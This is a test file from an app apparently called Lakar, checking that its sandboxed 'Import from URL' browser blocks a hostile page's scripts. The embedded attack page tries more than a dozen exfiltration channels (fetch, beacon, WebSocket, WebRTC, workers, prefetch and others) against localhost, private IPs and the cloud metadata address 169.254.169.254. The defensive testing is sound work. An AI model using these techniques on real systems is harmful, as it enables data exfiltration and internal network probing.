// Import from URL runs site scripts in a Chromium without a network (plan-import-exact-reader): a hostile page tries every
// way out against recording servers on this computer, and pages whose scripts misbehave are still imported.
import { createSocket, type Socket } from 'node:dgram';
import { mkdtemp, readFile, rm } from 'node:fs/promises';
import { createServer, type Server } from 'node:http';
import { createServer as createTcp, type Server as TcpServer } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { loadConfig, startDaemon, type RunningDaemon } from '../packages/daemon/src/index.ts';
import { bundleEntry } from '../packages/viewer/scripts/extension-bundle.mjs';
import { chromiumInstalled } from './support/browser.ts';
import { postJson } from './support/http.ts';
import { SITE } from './support/import-page.ts';

const baseConfig = { ...loadConfig({}), unsplashKeyFile: '/nonexistent/lakar-test/unsplash-access-key', pexelsKeyFile: '/nonexistent/lakar-test/pexels-api-key' };
const browsersPath = process.env.LAKAR_BROWSERS_PATH || baseConfig.browsersPath;

type Node = { id: string; type: string; name: string; children?: Node[] } & Record<string, unknown>;
const all = (n: Node): Node[] => [n, ...(n.children ?? []).flatMap(all)];
const byText = (root: Node, text: string) => all(root).find((n) => n.content === text);

describe.skipIf(!chromiumInstalled(browsersPath))('Import from URL: site scripts', () => {
  let d: RunningDaemon;
  let tmp: string;
  const pages = new Map<string, string>();
  const asked: string[] = [];
  let tcp: TcpServer;
  let http: Server;
  let udp: Socket;
  const touched: string[] = [];
  let ports: { tcp: number; http: number; udp: number };

  beforeAll(async () => {
    tmp = await mkdtemp(join(tmpdir(), 'lakar-import-isolation-'));
    await bundleEntry('page', join(tmp, 'viewer'));
    d = await startDaemon(
      { ...baseConfig, port: 0, dataDir: join(tmp, 'data'), viewerDir: join(tmp, 'viewer'), browsersPath, importScripts: 'on' },
      {
        pageFetch: async (url) => ({ html: pages.get(url)!, finalUrl: url, status: 200, contentType: 'text/html', title: 'Page', bytes: 1 }),
        resourceFetch: async (url) => {
          asked.push(url);
          throw new Error('blocked');
        },
      },
    );
    tcp = createTcp((s) => (touched.push('tcp'), s.destroy()));
    http = createServer((req, res) => (touched.push(`http ${req.url}`), res.end('x')));
    http.on('connection', () => touched.push('http connection'));
    udp = createSocket('udp4');
    udp.on('message', () => touched.push('udp'));
    await Promise.all([
      new Promise<void>((r) => tcp.listen(0, '127.0.0.1', () => r())),
      new Promise<void>((r) => http.listen(0, '127.0.0.1', () => r())),
      new Promise<void>((r) => udp.bind(0, '127.0.0.1', () => r())),
    ]);
    ports = { tcp: (tcp.address() as { port: number }).port, http: (http.address() as { port: number }).port, udp: udp.address().port };
  }, 90_000);
  afterAll(async () => {
    await d?.close();
    if (tmp) await rm(tmp, { recursive: true, force: true });
    await Promise.all([new Promise((r) => tcp.close(r)), new Promise((r) => http.close(r)), new Promise<void>((r) => udp.close(() => r()))]);
  });

  async function importUrl(slug: string) {
    await postJson(d.url, '/viewer/docs', { name: slug });
    const r = await postJson(d.url, `/viewer/docs/${slug}/import-url`, { url: `${SITE}/${slug}`, width: 1000 });
    expect(r.status, JSON.stringify(r.body.error)).toBe(200);
    const doc = JSON.parse(await readFile(join(tmp, 'data', 'docs', `${slug}.lakar.json`), 'utf8')) as { pages: { children: Node[] }[] };
    return doc.pages[0]!.children.find((n) => n.id === r.body.data.boardId)!;
  }

  it('cannot open a single connection to this computer or its network', async () => {
    pages.set(
      `${SITE}/attack`,
      `<!doctype html><title>Attack</title><body><p id="t">Waiting for scripts</p><script>
      const H = '127.0.0.1:${ports.http}', T = '127.0.0.1:${ports.tcp}', U = '127.0.0.1:${ports.udp}';
      const tries = [];
      const go = (name, f) => { try { const r = f(); tries.push(name); if (r && r.catch) r.catch(() => {}); } catch {} };
      for (const h of [H, T, 'localhost:${ports.http}', '[::1]:${ports.http}', '169.254.169.254', '10.0.0.1', '192.168.1.1', 'public.example.test']) {
        go('fetch', () => fetch('http://' + h + '/fetch'));
        go('post', () => fetch('http://' + h + '/post', { method: 'POST', body: 'x', mode: 'no-cors' }));
        go('beacon', () => navigator.sendBeacon('http://' + h + '/beacon', 'x'));
        go('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', 'http://' + h + '/xhr'); x.send(); });
        go('socket', () => new WebSocket('ws://' + h + '/ws'));
        go('events', () => new EventSource('http://' + h + '/events'));
        go('image', () => { new Image().src = 'http://' + h + '/image'; });
        go('link', () => { for (const rel of ['preconnect', 'dns-prefetch', 'prefetch', 'prerender', 'modulepreload', 'stylesheet', 'icon']) { const l = document.createElement('link'); l.rel = rel; l.href = 'http://' + h + '/' + rel; document.head.append(l); } });
        go('frame', () => { const f = document.createElement('iframe'); f.src = 'http://' + h + '/frame'; document.body.append(f); });
        go('media', () => { const v = document.createElement('video'); v.src = 'http://' + h + '/video'; v.autoplay = true; document.body.append(v); });
        go('import', () => import('http://' + h + '/module.js'));
        go('open', () => window.open('http://' + h + '/open'));
        go('form', () => { const f = document.createElement('form'); f.action = 'http://' + h + '/form'; f.target = '_blank'; document.body.append(f); f.submit(); });
        go('speculation', () => { const s = document.createElement('script'); s.type = 'speculationrules'; s.textContent = JSON.stringify({ prefetch: [{ source: 'list', urls: ['http://' + h + '/rules'] }] }); document.head.append(s); });
      }
      go('worker', () => new Worker(URL.createObjectURL(new Blob(['fetch("http://' + H + '/worker"); new WebSocket("ws://' + H + '/worker")']))));
      go('service', () => navigator.serviceWorker.register('/sw.js'));
      // A fresh frame may still have what was removed from the page.
      const clean = document.createElement('iframe'); clean.srcdoc = '<p>x</p>'; document.body.append(clean);
      for (const w of [window, clean.contentWindow]) go('rtc', () => { const P = w.RTCPeerConnection; const c = new P({ iceServers: [{ urls: ['stun:' + U, 'turn:' + U, 'turn:' + T + '?transport=tcp'], username: 'a', credential: 'b' }] }); c.createDataChannel('x'); c.createOffer().then((o) => c.setLocalDescription(o)); });
      go('transport', () => new WebTransport('https://' + U + '/'));
      document.getElementById('t').textContent = 'Scripts tried ' + tries.length + ' ways out of this page';
      </script></body>`,
    );
    asked.length = 0;
    const board = await importUrl('attack');
    expect(all(board).some((n) => /^Scripts tried \d{2,} ways/.test(String(n.content)))).toBe(true);
    await new Promise((r) => setTimeout(r, 500));
    expect(touched).toEqual([]);
    // What the page asked for went to the daemon's own fetch, which refuses private addresses; only plain GETs get there.
    expect(asked.length).toBeGreaterThan(0);
    expect(asked.filter((u) => /\/(post|beacon|frame|video|open|form|worker|events|ws)$/.test(u))).toEqual([]);
  }, 90_000);

  it('falls back to the page without scripts when they empty it or leave it', async () => {
    const words = '<h1>Words in the HTML</h1><p>This paragraph is part of the page before any script has run.</p>';
    pages.set(`${SITE}/emptied`, `<!doctype html><title>Emptied</title><body>${words}<script>document.body.innerHTML = ''</script></body>`);
    pages.set(`${SITE}/leaves`, `<!doctype html><title>Leaves</title><body>${words}<script>location.href = 'http://127.0.0.1:${ports.http}/away'</script></body>`);
    const [emptied, leaves] = await Promise.all([importUrl('emptied'), importUrl('leaves')]);
    for (const board of [emptied, leaves]) expect(byText(board, 'Words in the HTML')).toBeDefined();
    expect(touched).toEqual([]);
  }, 90_000);

  it('cuts an endless loop short and still imports the page', async () => {
    pages.set(`${SITE}/loop`, `<!doctype html><title>Loop</title><body><h1>Before the loop</h1><script>for (;;) {}</script></body>`);
    const board = await importUrl('loop');
    expect(byText(board, 'Before the loop')).toBeDefined();
  }, 90_000);
});
